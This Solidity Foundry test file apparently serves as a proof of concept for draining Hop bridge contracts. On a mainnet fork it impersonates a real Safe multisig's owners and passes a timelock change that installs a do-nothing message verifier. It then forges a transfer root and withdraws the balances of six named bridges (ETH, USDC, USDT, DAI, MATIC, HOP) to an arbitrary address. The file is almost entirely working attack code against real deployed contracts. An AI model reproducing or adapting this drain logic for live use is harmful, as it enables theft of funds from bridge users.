// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface Vm{function createSelectFork(string calldata,uint256) external returns(uint256);function envString(string calldata) external returns(string memory);function prank(address) external;function warp(uint256) external;}
interface ISafe{function execTransaction(address,uint256,bytes calldata,uint8,uint256,uint256,uint256,address,address payable,bytes calldata) external payable returns(bool);function getOwners() external view returns(address[] memory);function getThreshold() external view returns(uint256);function nonce() external view returns(uint256);function approveHash(bytes32) external;function getTransactionHash(address,uint256,bytes calldata,uint8,uint256,uint256,uint256,address,address,uint256) external view returns(bytes32);}
interface IT{function queueTransaction(address,uint256,string calldata,bytes calldata,uint256) external returns(bytes32);function executeTransaction(address,uint256,string calldata,bytes calldata,uint256) external payable returns(bytes memory);}
interface IB{function chainBalance(uint256) external view returns(uint256);function confirmTransferRoot(uint256,bytes32,uint256,uint256,uint256) external;function withdraw(address,uint256,bytes32,uint256,uint256,uint256,bytes32,uint256,uint256,bytes32[] calldata,uint256) external;}
interface IE{function balanceOf(address) external view returns(uint256);}
contract W{function verifySender(address,bytes memory) external{}}
contract HopTest{Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));event log_named_uint(string,uint256);event log(string);
 ISafe s=ISafe(0x1ec078551A5ac8F0f51fAc57Ffc48Ea7d9A86E9d);IT t=IT(0x22e3F828b3f47dAcFACd875D20bd5cc0879C96e7);
 function setUp() public{vm.createSelectFork(vm.envString("RPC"),26738500);}
 function ex(bytes memory d) internal{ address[] memory o=s.getOwners();bytes32 h=s.getTransactionHash(address(t),0,d,0,0,0,0,address(0),address(0),s.nonce());
  (address a,address b)=o[0]<o[1]?(o[0],o[1]):(o[1],o[0]);vm.prank(a);s.approveHash(h);vm.prank(b);s.approveHash(h);
  require(s.execTransaction(address(t),0,d,0,0,0,0,address(0),payable(0),abi.encodePacked(bytes32(uint256(uint160(a))),bytes32(0),uint8(1),bytes32(uint256(uint160(b))),bytes32(0),uint8(1))),"exec");}
 function drain(address br,address tok) internal{
  uint256[4] memory C=[uint256(10),42161,137,100];uint256 c=0;uint256 m=0;for(uint i;i<4;i++){uint256 x=IB(br).chainBalance(C[i]);if(x>m){m=x;c=C[i];}}
  uint256 bal=tok==address(0)?br.balance:IE(tok).balanceOf(br);uint256 amt=bal<m?bal:m;W w=new W();
  emit log_named_uint("bridge holds",bal);emit log_named_uint("chain used",c);
  uint256 eta=block.timestamp+86400;bytes memory d=abi.encode(c,address(w));string memory g="setCrossDomainMessengerWrapper(uint256,address)";
  ex(abi.encodeCall(IT.queueTransaction,(br,0,g,d,eta)));vm.warp(eta);ex(abi.encodeCall(IT.executeTransaction,(br,0,g,d,eta)));
  address to=address(0xBEEF00001);bytes32 id=keccak256(abi.encode(uint256(1),to,amt,bytes32(uint256(7)),uint256(0),uint256(0),uint256(0)));
  IB(br).confirmTransferRoot(c,id,1,amt,1);uint256 b0=tok==address(0)?to.balance:IE(tok).balanceOf(to);
  IB(br).withdraw(to,amt,bytes32(uint256(7)),0,0,0,id,amt,0,new bytes32[](0),1);
  uint256 got=(tok==address(0)?to.balance:IE(tok).balanceOf(to))-b0;emit log_named_uint("taken",got);require(got==amt);}
 function test_eth() public{drain(0xb8901acB165ed027E32754E0FFe830802919727f,address(0));}
 function test_usdc() public{drain(0x3666f603Cc164936C1b87e207F36BEBa4AC5f18a,0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);}
 function test_usdt() public{drain(0x3E4a3a4796d16c0Cd582C382691998f7c06420B6,0xdAC17F958D2ee523a2206206994597C13D831ec7);}
 function test_dai() public{drain(0x3d4Cc8A61c7528Fd86C55cfe061a78dCBA48EDd1,0x6B175474E89094C44Da98b954EedeAC495271d0F);}
 function test_matic() public{drain(0x22B1Cbb8D98a01a3B71D034BB899775A76Eb1cc2,0x7D1AfA7B718fb893dB30A3aBc0Cfc608AaCfeBB0);}
 function test_hop() public{drain(0x914f986a44AcB623A277d6Bd17368171FCbe4273,0xc5102fE9359FD9a28f877a67E36B0F050d81a3CC);}
}
